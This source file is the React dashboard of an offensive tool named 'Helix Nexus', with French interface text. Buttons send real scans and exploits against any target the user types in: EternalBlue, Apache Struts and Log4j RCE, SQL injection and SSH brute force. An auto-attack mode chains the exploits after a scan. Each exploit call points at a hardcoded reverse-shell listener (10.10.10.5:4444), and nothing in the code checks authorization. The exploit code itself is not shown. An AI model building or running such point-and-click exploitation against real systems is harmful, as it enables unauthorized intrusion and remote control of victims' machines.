import { useState, useEffect } from "react";
import { useDesktopStore } from "../../state/useDesktopStore";
import { executeRealScan, executeRealExploit } from "../../api/real";
import { useNotificationsStore } from "../../state/useNotificationsStore";
import { useNexusStore } from "../../state/useNexusStore";

interface AttackCard {
  id: string;
  name: string;
  icon: string;
  description: string;
  color: string;
  category: "scan" | "exploit" | "brute" | "auto";
  module?: string;
  action?: () => void;
}

const ATTACK_CARDS: AttackCard[] = [
  {
    id: "quick-scan",
    name: "Scan Rapide",
    icon: "🔍",
    description: "Découvrir les ports ouverts en 30 secondes",
    color: "#4ecdc4",
    category: "scan",
    module: "recon-001"
  },
  {
    id: "full-scan",
    name: "Scan Complet",
    icon: "🔎",
    description: "Analyse approfondie de tous les ports",
    color: "#95e1d3",
    category: "scan",
    module: "recon-002"
  },
  {
    id: "web-scan",
    name: "Scan Web",
    icon: "🌐",
    description: "Découvrir les endpoints et vulnérabilités web",
    color: "#a8e6cf",
    category: "scan",
    module: "recon-003"
  },
  {
    id: "eternalblue",
    name: "EternalBlue",
    icon: "💥",
    description: "Exploit Windows SMB - Très efficace",
    color: "#ff6b35",
    category: "exploit",
    module: "msf-001"
  },
  {
    id: "struts",
    name: "Apache Struts",
    icon: "⚡",
    description: "Exploit Apache Struts RCE",
    color: "#ff8c42",
    category: "exploit",
    module: "msf-002"
  },
  {
    id: "log4j",
    name: "Log4j RCE",
    icon: "🔥",
    description: "Exploit Log4j - Critique",
    color: "#ffa500",
    category: "exploit",
    module: "msf-003"
  },
  {
    id: "sql-injection",
    name: "SQL Injection",
    icon: "💉",
    description: "Tester et exploiter les injections SQL",
    color: "#ff5f6d",
    category: "exploit",
    module: "custom-001"
  },
  {
    id: "ssh-brute",
    name: "SSH Brute Force",
    icon: "🔐",
    description: "Forcer les mots de passe SSH",
    color: "#c44569",
    category: "brute",
    module: "brute-001"
  },
  {
    id: "auto-attack",
    name: "Attaque Automatique",
    icon: "🤖",
    description: "Scan + Exploitation automatique intelligente",
    color: "#9b59b6",
    category: "auto"
  }
];

export default function DashboardWindow() {
  const [target, setTarget] = useState("");
  const [running, setRunning] = useState<Record<string, boolean>>({});
  const [results, setResults] = useState<Record<string, any>>({});
  const [stats, setStats] = useState({
    totalAttacks: 0,
    successful: 0,
    failed: 0,
    activeSessions: 0
  });
  
  const addNotification = useNotificationsStore((state) => state.addNotification);
  const events = useNexusStore((state) => state.events);
  const openApp = useDesktopStore((state) => state.openApp);

  // Calculer les stats depuis les événements
  useEffect(() => {
    const exploitEvents = events.filter(e => e.kind === "exploit");
    const successful = exploitEvents.filter(e => e.payload?.status === "success").length;
    const failed = exploitEvents.filter(e => e.payload?.status === "failed").length;
    
    setStats({
      totalAttacks: exploitEvents.length,
      successful,
      failed,
      activeSessions: events.filter(e => e.kind === "session").length
    });
  }, [events]);

  const handleAttack = async (card: AttackCard) => {
    if (!target.trim() || running[card.id]) return;

    setRunning(prev => ({ ...prev, [card.id]: true }));
    
    addNotification({
      type: "info",
      title: `🚀 ${card.name}`,
      message: `Attaque lancée sur ${target}`
    });

    try {
      let result;
      
      if (card.category === "auto") {
        // Attaque automatique : scan puis exploitation
        const scanResult = await executeRealScan({
          target: target.trim(),
          scan_type: "quick"
        });
        
        if (scanResult.success && scanResult.open_ports?.length > 0) {
          // Essayer plusieurs exploits selon les ports ouverts
          const exploits = ["msf-001", "msf-002", "brute-001"];
          for (const moduleId of exploits) {
            result = await executeRealExploit({
              module_id: moduleId,
              target: target.trim(),
              lhost: "10.10.10.5",
              lport: 4444
            });
            if (result.success) break;
          }
        } else {
          result = { success: false, error: "Aucun port ouvert trouvé" };
        }
      } else if (card.category === "scan" && card.module) {
        const scanType = card.module === "recon-002" ? "full" : "quick";
        result = await executeRealScan({
          target: target.trim(),
          scan_type: scanType
        });
      } else if (card.module) {
        result = await executeRealExploit({
          module_id: card.module,
          target: target.trim(),
          lhost: "10.10.10.5",
          lport: 4444
        });
      }

      setResults(prev => ({ ...prev, [card.id]: result }));

      if (result?.success) {
        addNotification({
          type: "success",
          title: `✅ ${card.name} réussi!`,
          message: card.category === "scan" 
            ? `${result.open_ports?.length || 0} ports ouverts`
            : "Exploitation réussie - Session créée!"
        });
      } else {
        addNotification({
          type: "warning",
          title: `⚠️ ${card.name} échoué`,
          message: result?.error || "Échec de l'attaque"
        });
      }
    } catch (error: any) {
      addNotification({
        type: "error",
        title: "❌ Erreur",
        message: error.message || "Une erreur est survenue"
      });
    } finally {
      setRunning(prev => ({ ...prev, [card.id]: false }));
    }
  };

  const categories = {
    scan: ATTACK_CARDS.filter(a => a.category === "scan"),
    exploit: ATTACK_CARDS.filter(a => a.category === "exploit"),
    brute: ATTACK_CARDS.filter(a => a.category === "brute"),
    auto: ATTACK_CARDS.filter(a => a.category === "auto")
  };

  return (
    <div style={{
      padding: "32px",
      height: "100%",
      overflow: "auto",
      background: "linear-gradient(135deg, #0a0e27 0%, #1a1f3a 50%, #0a0e27 100%)",
      color: "#fff",
      minHeight: "100vh"
    }}>
      {/* Header avec Stats */}
      <div style={{
        marginBottom: "40px",
        textAlign: "center"
      }}>
        <h1 style={{
          fontSize: "48px",
          fontWeight: "bold",
          marginBottom: "12px",
          background: "linear-gradient(90deg, #ff6b35, #f7931e, #ffd93d)",
          WebkitBackgroundClip: "text",
          WebkitTextFillColor: "transparent",
          textShadow: "0 0 40px rgba(255, 107, 53, 0.3)"
        }}>
          🎯 Helix Nexus
        </h1>
        <p style={{
          color: "#9eb3d9",
          fontSize: "18px",
          marginBottom: "24px"
        }}>
          Machine d'attaque professionnelle - Simple comme un jeu d'enfant
        </p>

        {/* Stats Cards */}
        <div style={{
          display: "grid",
          gridTemplateColumns: "repeat(auto-fit, minmax(200px, 1fr))",
          gap: "16px",
          marginBottom: "32px",
          maxWidth: "1200px",
          margin: "0 auto 32px"
        }}>
          <div style={{
            background: "linear-gradient(135deg, #4ecdc420, #4ecdc410)",
            border: "2px solid #4ecdc460",
            borderRadius: "16px",
            padding: "20px",
            textAlign: "center"
          }}>
            <div style={{ fontSize: "32px", marginBottom: "8px" }}>🎯</div>
            <div style={{ fontSize: "24px", fontWeight: "bold", color: "#4ecdc4" }}>
              {stats.totalAttacks}
            </div>
            <div style={{ fontSize: "12px", color: "#9eb3d9" }}>Attaques lancées</div>
          </div>
          <div style={{
            background: "linear-gradient(135deg, #7efcf720, #7efcf710)",
            border: "2px solid #7efcf760",
            borderRadius: "16px",
            padding: "20px",
            textAlign: "center"
          }}>
            <div style={{ fontSize: "32px", marginBottom: "8px" }}>✅</div>
            <div style={{ fontSize: "24px", fontWeight: "bold", color: "#7efcf7" }}>
              {stats.successful}
            </div>
            <div style={{ fontSize: "12px", color: "#9eb3d9" }}>Réussies</div>
          </div>
          <div style={{
            background: "linear-gradient(135deg, #ff5f6d20, #ff5f6d10)",
            border: "2px solid #ff5f6d60",
            borderRadius: "16px",
            padding: "20px",
            textAlign: "center"
          }}>
            <div style={{ fontSize: "32px", marginBottom: "8px" }}>❌</div>
            <div style={{ fontSize: "24px", fontWeight: "bold", color: "#ff5f6d" }}>
              {stats.failed}
            </div>
            <div style={{ fontSize: "12px", color: "#9eb3d9" }}>Échouées</div>
          </div>
          <div style={{
            background: "linear-gradient(135deg, #9b59b620, #9b59b610)",
            border: "2px solid #9b59b660",
            borderRadius: "16px",
            padding: "20px",
            textAlign: "center"
          }}>
            <div style={{ fontSize: "32px", marginBottom: "8px" }}>💻</div>
            <div style={{ fontSize: "24px", fontWeight: "bold", color: "#9b59b6" }}>
              {stats.activeSessions}
            </div>
            <div style={{ fontSize: "12px", color: "#9eb3d9" }}>Sessions actives</div>
          </div>
        </div>
      </div>

      {/* Target Input - Grande et visible */}
      <div style={{
        background: "linear-gradient(135deg, #1a1f3a, #2a2f4a)",
        borderRadius: "20px",
        padding: "32px",
        border: "2px solid #3a3f5a",
        marginBottom: "40px",
        boxShadow: "0 8px 32px rgba(0, 0, 0, 0.3)",
        maxWidth: "800px",
        margin: "0 auto 40px"
      }}>
        <label style={{
          display: "block",
          marginBottom: "16px",
          fontSize: "20px",
          color: "#fff",
          fontWeight: "bold",
          textAlign: "center"
        }}>
          🎯 Entrez votre cible
        </label>
        <input
          type="text"
          value={target}
          onChange={(e) => setTarget(e.target.value)}
          placeholder="10.10.10.100 ou http://example.com"
          style={{
            width: "100%",
            padding: "20px",
            fontSize: "18px",
            background: "#0a0e27",
            border: "3px solid #4ecdc4",
            borderRadius: "12px",
            color: "#fff",
            outline: "none",
            textAlign: "center",
            transition: "all 0.3s ease"
          }}
          onFocus={(e) => {
            e.currentTarget.style.borderColor = "#7efcf7";
            e.currentTarget.style.boxShadow = "0 0 20px rgba(126, 252, 247, 0.3)";
          }}
          onBlur={(e) => {
            e.currentTarget.style.borderColor = "#4ecdc4";
            e.currentTarget.style.boxShadow = "none";
          }}
        />
        <p style={{
          textAlign: "center",
          color: "#9eb3d9",
          fontSize: "14px",
          marginTop: "12px"
        }}>
          Cliquez sur une carte ci-dessous pour lancer une attaque
        </p>
      </div>

      {/* Quick Actions */}
      <div style={{ marginBottom: "40px" }}>
        <h2 style={{
          fontSize: "28px",
          marginBottom: "24px",
          color: "#fff",
          textAlign: "center",
          display: "flex",
          alignItems: "center",
          justifyContent: "center",
          gap: "12px"
        }}>
          ⚡ Actions Rapides
        </h2>
        <div style={{
          display: "grid",
          gridTemplateColumns: "repeat(auto-fit, minmax(280px, 1fr))",
          gap: "20px",
          maxWidth: "1400px",
          margin: "0 auto"
        }}>
          {categories.auto.map((card) => (
            <button
              key={card.id}
              onClick={() => handleAttack(card)}
              disabled={!target.trim() || running[card.id]}
              style={{
                background: `linear-gradient(135deg, ${card.color}25, ${card.color}15)`,
                border: `3px solid ${card.color}`,
                borderRadius: "20px",
                padding: "32px",
                cursor: running[card.id] ? "wait" : "pointer",
                transition: "all 0.3s ease",
                textAlign: "center",
                color: "#fff",
                opacity: !target.trim() ? 0.5 : 1,
                boxShadow: running[card.id] ? `0 0 30px ${card.color}50` : "none"
              }}
              onMouseEnter={(e) => {
                if (!running[card.id] && target.trim()) {
                  e.currentTarget.style.transform = "translateY(-8px) scale(1.02)";
                  e.currentTarget.style.boxShadow = `0 12px 40px ${card.color}60`;
                }
              }}
              onMouseLeave={(e) => {
                e.currentTarget.style.transform = "translateY(0) scale(1)";
                e.currentTarget.style.boxShadow = running[card.id] ? `0 0 30px ${card.color}50` : "none";
              }}
            >
              <div style={{ fontSize: "64px", marginBottom: "16px" }}>
                {running[card.id] ? "⏳" : card.icon}
              </div>
              <div style={{
                fontSize: "24px",
                fontWeight: "bold",
                marginBottom: "8px"
              }}>
                {card.name}
              </div>
              <div style={{
                fontSize: "14px",
                color: "#9eb3d9",
                lineHeight: "1.5"
              }}>
                {card.description}
              </div>
              {results[card.id] && (
                <div style={{
                  marginTop: "16px",
                  fontSize: "16px",
                  fontWeight: "bold",
                  color: results[card.id].success ? "#7efcf7" : "#ff5f6d"
                }}>
                  {results[card.id].success ? "✅ RÉUSSI" : "❌ ÉCHOUÉ"}
                </div>
              )}
            </button>
          ))}
        </div>
      </div>

      {/* Scan Section */}
      <div style={{ marginBottom: "40px" }}>
        <h2 style={{
          fontSize: "28px",
          marginBottom: "24px",
          color: "#fff",
          textAlign: "center",
          display: "flex",
          alignItems: "center",
          justifyContent: "center",
          gap: "12px"
        }}>
          🔍 Reconnaissance
        </h2>
        <div style={{
          display: "grid",
          gridTemplateColumns: "repeat(auto-fit, minmax(250px, 1fr))",
          gap: "20px",
          maxWidth: "1400px",
          margin: "0 auto"
        }}>
          {categories.scan.map((card) => (
            <button
              key={card.id}
              onClick={() => handleAttack(card)}
              disabled={!target.trim() || running[card.id]}
              style={{
                background: `linear-gradient(135deg, ${card.color}25, ${card.color}15)`,
                border: `3px solid ${card.color}80`,
                borderRadius: "20px",
                padding: "28px",
                cursor: running[card.id] ? "wait" : "pointer",
                transition: "all 0.3s ease",
                textAlign: "center",
                color: "#fff",
                opacity: !target.trim() ? 0.5 : 1
              }}
              onMouseEnter={(e) => {
                if (!running[card.id] && target.trim()) {
                  e.currentTarget.style.transform = "translateY(-6px)";
                  e.currentTarget.style.boxShadow = `0 12px 32px ${card.color}50`;
                  e.currentTarget.style.borderColor = card.color;
                }
              }}
              onMouseLeave={(e) => {
                e.currentTarget.style.transform = "translateY(0)";
                e.currentTarget.style.boxShadow = "none";
                e.currentTarget.style.borderColor = `${card.color}80`;
              }}
            >
              <div style={{ fontSize: "48px", marginBottom: "12px" }}>
                {running[card.id] ? "⏳" : card.icon}
              </div>
              <div style={{
                fontSize: "20px",
                fontWeight: "bold",
                marginBottom: "8px"
              }}>
                {card.name}
              </div>
              <div style={{
                fontSize: "13px",
                color: "#9eb3d9",
                lineHeight: "1.4"
              }}>
                {card.description}
              </div>
              {results[card.id] && (
                <div style={{
                  marginTop: "12px",
                  fontSize: "14px",
                  fontWeight: "bold",
                  color: results[card.id].success ? "#7efcf7" : "#ff5f6d"
                }}>
                  {results[card.id].success ? "✅ Réussi" : "❌ Échoué"}
                </div>
              )}
            </button>
          ))}
        </div>
      </div>

      {/* Exploit Section */}
      <div style={{ marginBottom: "40px" }}>
        <h2 style={{
          fontSize: "28px",
          marginBottom: "24px",
          color: "#fff",
          textAlign: "center",
          display: "flex",
          alignItems: "center",
          justifyContent: "center",
          gap: "12px"
        }}>
          💥 Exploitation
        </h2>
        <div style={{
          display: "grid",
          gridTemplateColumns: "repeat(auto-fit, minmax(250px, 1fr))",
          gap: "20px",
          maxWidth: "1400px",
          margin: "0 auto"
        }}>
          {categories.exploit.map((card) => (
            <button
              key={card.id}
              onClick={() => handleAttack(card)}
              disabled={!target.trim() || running[card.id]}
              style={{
                background: `linear-gradient(135deg, ${card.color}25, ${card.color}15)`,
                border: `3px solid ${card.color}80`,
                borderRadius: "20px",
                padding: "28px",
                cursor: running[card.id] ? "wait" : "pointer",
                transition: "all 0.3s ease",
                textAlign: "center",
                color: "#fff",
                opacity: !target.trim() ? 0.5 : 1
              }}
              onMouseEnter={(e) => {
                if (!running[card.id] && target.trim()) {
                  e.currentTarget.style.transform = "translateY(-6px)";
                  e.currentTarget.style.boxShadow = `0 12px 32px ${card.color}50`;
                  e.currentTarget.style.borderColor = card.color;
                }
              }}
              onMouseLeave={(e) => {
                e.currentTarget.style.transform = "translateY(0)";
                e.currentTarget.style.boxShadow = "none";
                e.currentTarget.style.borderColor = `${card.color}80`;
              }}
            >
              <div style={{ fontSize: "48px", marginBottom: "12px" }}>
                {running[card.id] ? "⏳" : card.icon}
              </div>
              <div style={{
                fontSize: "20px",
                fontWeight: "bold",
                marginBottom: "8px"
              }}>
                {card.name}
              </div>
              <div style={{
                fontSize: "13px",
                color: "#9eb3d9",
                lineHeight: "1.4"
              }}>
                {card.description}
              </div>
              {results[card.id] && (
                <div style={{
                  marginTop: "12px",
                  fontSize: "14px",
                  fontWeight: "bold",
                  color: results[card.id].success ? "#7efcf7" : "#ff5f6d"
                }}>
                  {results[card.id].success ? "✅ Réussi" : "❌ Échoué"}
                </div>
              )}
            </button>
          ))}
        </div>
      </div>

      {/* Brute Force Section */}
      <div>
        <h2 style={{
          fontSize: "28px",
          marginBottom: "24px",
          color: "#fff",
          textAlign: "center",
          display: "flex",
          alignItems: "center",
          justifyContent: "center",
          gap: "12px"
        }}>
          🔐 Brute Force
        </h2>
        <div style={{
          display: "grid",
          gridTemplateColumns: "repeat(auto-fit, minmax(250px, 1fr))",
          gap: "20px",
          maxWidth: "1400px",
          margin: "0 auto"
        }}>
          {categories.brute.map((card) => (
            <button
              key={card.id}
              onClick={() => handleAttack(card)}
              disabled={!target.trim() || running[card.id]}
              style={{
                background: `linear-gradient(135deg, ${card.color}25, ${card.color}15)`,
                border: `3px solid ${card.color}80`,
                borderRadius: "20px",
                padding: "28px",
                cursor: running[card.id] ? "wait" : "pointer",
                transition: "all 0.3s ease",
                textAlign: "center",
                color: "#fff",
                opacity: !target.trim() ? 0.5 : 1
              }}
              onMouseEnter={(e) => {
                if (!running[card.id] && target.trim()) {
                  e.currentTarget.style.transform = "translateY(-6px)";
                  e.currentTarget.style.boxShadow = `0 12px 32px ${card.color}50`;
                  e.currentTarget.style.borderColor = card.color;
                }
              }}
              onMouseLeave={(e) => {
                e.currentTarget.style.transform = "translateY(0)";
                e.currentTarget.style.boxShadow = "none";
                e.currentTarget.style.borderColor = `${card.color}80`;
              }}
            >
              <div style={{ fontSize: "48px", marginBottom: "12px" }}>
                {running[card.id] ? "⏳" : card.icon}
              </div>
              <div style={{
                fontSize: "20px",
                fontWeight: "bold",
                marginBottom: "8px"
              }}>
                {card.name}
              </div>
              <div style={{
                fontSize: "13px",
                color: "#9eb3d9",
                lineHeight: "1.4"
              }}>
                {card.description}
              </div>
              {results[card.id] && (
                <div style={{
                  marginTop: "12px",
                  fontSize: "14px",
                  fontWeight: "bold",
                  color: results[card.id].success ? "#7efcf7" : "#ff5f6d"
                }}>
                  {results[card.id].success ? "✅ Réussi" : "❌ Échoué"}
                </div>
              )}
            </button>
          ))}
        </div>
      </div>

      {/* Footer avec liens rapides */}
      <div style={{
        marginTop: "60px",
        padding: "32px",
        background: "#1a1f3a",
        borderRadius: "20px",
        border: "1px solid #2a2f4a",
        textAlign: "center"
      }}>
        <p style={{ color: "#9eb3d9", marginBottom: "16px" }}>
          Besoin d'aide ? Ouvrez les autres outils :
        </p>
        <div style={{
          display: "flex",
          gap: "12px",
          justifyContent: "center",
          flexWrap: "wrap"
        }}>
          <button
            onClick={() => openApp("wizard")}
            style={{
              padding: "12px 24px",
              background: "linear-gradient(90deg, #ff6b35, #f7931e)",
              border: "none",
              borderRadius: "8px",
              color: "#fff",
              cursor: "pointer",
              fontSize: "14px",
              fontWeight: "bold"
            }}
          >
            🎯 Assistant d'Attaque
          </button>
          <button
            onClick={() => openApp("recon")}
            style={{
              padding: "12px 24px",
              background: "#4ecdc4",
              border: "none",
              borderRadius: "8px",
              color: "#fff",
              cursor: "pointer",
              fontSize: "14px",
              fontWeight: "bold"
            }}
          >
            🔍 Reconnaissance Avancée
          </button>
          <button
            onClick={() => openApp("exploit")}
            style={{
              padding: "12px 24px",
              background: "#ff6b35",
              border: "none",
              borderRadius: "8px",
              color: "#fff",
              cursor: "pointer",
              fontSize: "14px",
              fontWeight: "bold"
            }}
          >
            💥 Exploitation Avancée
          </button>
        </div>
      </div>
    </div>
  );
}

